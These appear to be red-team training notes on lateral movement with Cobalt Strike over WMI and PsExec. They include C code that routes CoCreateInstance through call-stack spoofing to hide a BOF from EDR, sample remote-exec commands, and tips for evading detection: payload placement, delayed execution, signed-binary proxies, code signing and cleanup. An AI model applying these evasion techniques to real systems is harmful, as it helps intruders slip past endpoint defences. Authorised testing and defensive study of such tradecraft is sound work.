# Lateral Movement

## WMI

The `remote-exec wmi` command is implemented as a BOF which uses _combase.dll!CoCreateInstance_ to instantiate the COM object required to interact with WMI on the remote machine.  This in-turn causes a load library event for _wbemprox.dll_.  Since BOFs run from unbacked memory, this will typically generate an alert.

```
C:\Windows\System32\KernelBase.dll!LoadLibraryExW+0xe6
C:\Windows\System32\combase.dll!CoReleaseServerProcess+0xee9
C:\Windows\System32\combase.dll!CoReleaseServerProcess+0x9b0
C:\Windows\System32\combase.dll!CoReleaseServerProcess+0x24ce
C:\Windows\System32\combase.dll!CoCreateFreeThreadedMarshaler+0x67f1
C:\Windows\System32\combase.dll!CoReleaseServerProcess+0x391
C:\Windows\System32\combase.dll!CoCancelCall+0x1e65
C:\Windows\System32\combase.dll!HSTRING_UserSize64+0x80d
C:\Windows\System32\combase.dll!InternalCAggIdRelease+0x727
C:\Windows\System32\combase.dll!CoRevokeDeviceCatalog+0x1297
C:\Windows\System32\combase.dll!InternalCAggIdRelease+0x155d
C:\Windows\System32\combase.dll!CStdStubBuffer_AddRef+0xfe1
C:\Windows\System32\combase.dll!IsErrorPropagationEnabled+0x58e
C:\Windows\System32\combase.dll!HSTRING_UserSize64+0x80d
C:\Windows\System32\combase.dll!CoWaitForMultipleHandles+0x775e
C:\Windows\System32\combase.dll!HSTRING_UserSize64+0x80d
C:\Windows\System32\combase.dll!CoCreateFreeThreadedMarshaler+0x4722
C:\Windows\System32\combase.dll!CoCreateFreeThreadedMarshaler+0x355b
C:\Windows\System32\combase.dll!CoCreateInstance+0x120
Unbacked+0x124
```

Beacon's BOF loader uses _LoadLibraryA_ and _GetProcAddress_ to resolve the imports of a BOF, and since our loader is already hooking these, we can redirect the _CoCreateInstance_ call through a call stack spoofing implementation.

```c
#include <combaseapi.h>

DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoCreateInstance ( REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID * );

HRESULT WINAPI _CoCreateInstance ( REFCLSID rclsid, LPUNKNOWN pUnkOuter, DWORD dwClsContext, REFIID riid, LPVOID * ppv )
{
    FUNCTION_CALL call = { 0 };

    call.ptr  = ( PVOID ) ( OLE32$CoCreateInstance );
    call.argc = 5;

    call.args [ 0 ] = spoof_arg ( rclsid );
    call.args [ 1 ] = spoof_arg ( pUnkOuter );
    call.args [ 2 ] = spoof_arg ( dwClsContext );
    call.args [ 3 ] = spoof_arg ( riid );
    call.args [ 4 ] = spoof_arg ( ppv );

    return ( HRESULT ) spoof_call ( &call );
}
```

hooks.c

```
addhook "OLE32$CoCreateInstance" "_CoCreateInstance"
```

pico.spec

> [!INFO] Info
> This technique in Cobalt Strike requires you to manually upload a payload to the target. If you're going to use an executable, you're better off uploading it somewhere 'sensible', like System32 or Program Files. Executing payloads from unusual directories is more likely to be flagged as suspicious.

### Suspicious/Unsigned execution via network logon

EDRs will almost certainly alert when a recently created file is executed via a network logon.  The window for 'recently' will obviously vary between vendors, but you could potentially upload the payload, go for a coffee, and then run it when you get back.  You may also be able to run a payload via a trusted/signed file (LOLBAS-style), so there could be a difference between `remote-exec wmi lon-dc-1 C:\Windows\System32\smb.exe` and `remote-exec wmi lon-dc-1 cmd /c C:\Windows\System32\smb.exe` between EDRs.

Signing the payload with a code-signing certificate may also help.

## PsExec

The use of PsExec is usually detected due to a service being created with a UNC _binPath_, such as _\[target]\ADMIN$\foo.exe_.  This is the behaviour of Beacon's built-in `jump psexec[64]` command.  You could write a custom Aggressor script to use *C:\Windows* (or some other directory) instead; or an alternate technique like SCShell, as this already [uses System32](https://github.com/Mr-Un1k0d3r/SCShell/blob/master/CS-BOF/scshell.cna#L68).  You could also upload the payload manually and execute it using `remote-exec psexec` (but don't forget to delete it afterwards).

> [!INFO] Info
> Remember that the service payload is the only one that performs remote injection.  You will therefore certainly want to load the Artifact Kit to control the spawnto, etc.
